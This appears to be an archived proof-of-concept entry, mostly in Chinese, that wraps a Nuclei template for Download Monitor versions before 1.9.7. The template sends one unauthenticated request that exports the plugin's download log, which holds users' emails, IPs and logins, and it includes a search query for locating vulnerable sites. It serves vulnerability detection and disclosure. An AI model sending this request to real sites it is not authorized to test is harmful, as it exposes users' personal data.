---
title: 'download-monitor-unauth-log-export: Download Monitor < 1.9.7 - Unauthenticated Download Log Export'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Download Monitor
published: '2026-05-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/download-monitor-unauth-log-export.yaml
biupoc_url: https://poc.biu.life/ti/cyl_Juz9m8R--ncY0Djlym-nLz4E9zU1G5IjikrBbhmtqHBHnva4hvwI2aydfVUTWVek1G2Ecp-yDmfh9852WbSF50hFpyaPrRQ8qoZW_ojPgI15y-lCEiXhwHJV7giZ-dtz
references:
- https://wpscan.com/vulnerability/a9d39906-1704-43c9-a503-759c72ab465e/
- https://pentest-tools.com/vulnerabilities-exploits/download-monitor-197-unauthenticated-download-log-export_29212
- https://wpscan.com/plugin/download-monitor/
- https://projectdiscovery/nuclei-templates
- https://cve.imfht.com/poc_detail/d83b6ade6396167a534677ca3f24747cc74985b0
---

# download-monitor-unauth-log-export: Download Monitor < 1.9.7 - Unauthenticated Download Log Export

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cyl_Juz9m8R--ncY0Djlym-nLz4E9zU1G5IjikrBbhmtqHBHnva4hvwI2aydfVUTWVek1G2Ecp-yDmfh9852WbSF50hFpyaPrRQ8qoZW_ojPgI15y-lCEiXhwHJV7giZ-dtz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Download Monitor
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

Detected Download Monitor plugin before 1.9.7 exposed the full download log CSV to unauthenticated users, revealing fields including User Login, User Email, User IP, and User Agent for every recorded download.

## PoC

```yaml
id: download-monitor-unauth-log-export

info:
  name: Download Monitor < 1.9.7 - Unauthenticated Download Log Export
  author: 0x_Akoko
  severity: high
  description: |
   Detected Download Monitor plugin before 1.9.7 exposed the full download log CSV to unauthenticated users, revealing fields including User Login, User Email, User IP, and User Agent for every recorded download.
  reference:
    - https://github.com/download-monitor/download-monitor/commit/72d76b34a372101f0f68e904c1665f688797b662
    - https://wordpress.org/plugins/download-monitor/
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="WordPress" && body="download-monitor"
  tags: wordpress,wp-plugin,download-monitor,unauth,disclosure,exposure

http:
  - raw:
      - |
        GET /wp-admin/admin-ajax.php?action=test&dlm_download_logs=true HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "status_code == 200"
          - "contains(header, 'attachment; filename=download_log.csv')"
          - "contains_all(body, 'Download ID', 'User Email', 'User IP')"
        condition: and
# digest: 4a0a004730450221009300b23227fe0b855e14c36f8d638195d526ba71438dcdef8150cd8ffb4824030220061e01bb53ce3377cfe2ab9d3fa47ad3019134d83ce92855c8f45cfaadb186bc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_download-monitor-unauth-log-export-download-monitor-1-9-7-unauthenticated-download-log-exp.yaml`](../../pocs/2026/2026_download-monitor-unauth-log-export-download-monitor-1-9-7-unauthenticated-download-log-exp.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/download-monitor-unauth-log-export.yaml
- https://wpscan.com/vulnerability/a9d39906-1704-43c9-a503-759c72ab465e/
- https://pentest-tools.com/vulnerabilities-exploits/download-monitor-197-unauthenticated-download-log-export_29212
- https://wpscan.com/plugin/download-monitor/
- https://projectdiscovery/nuclei-templates
- https://cve.imfht.com/poc_detail/d83b6ade6396167a534677ca3f24747cc74985b0
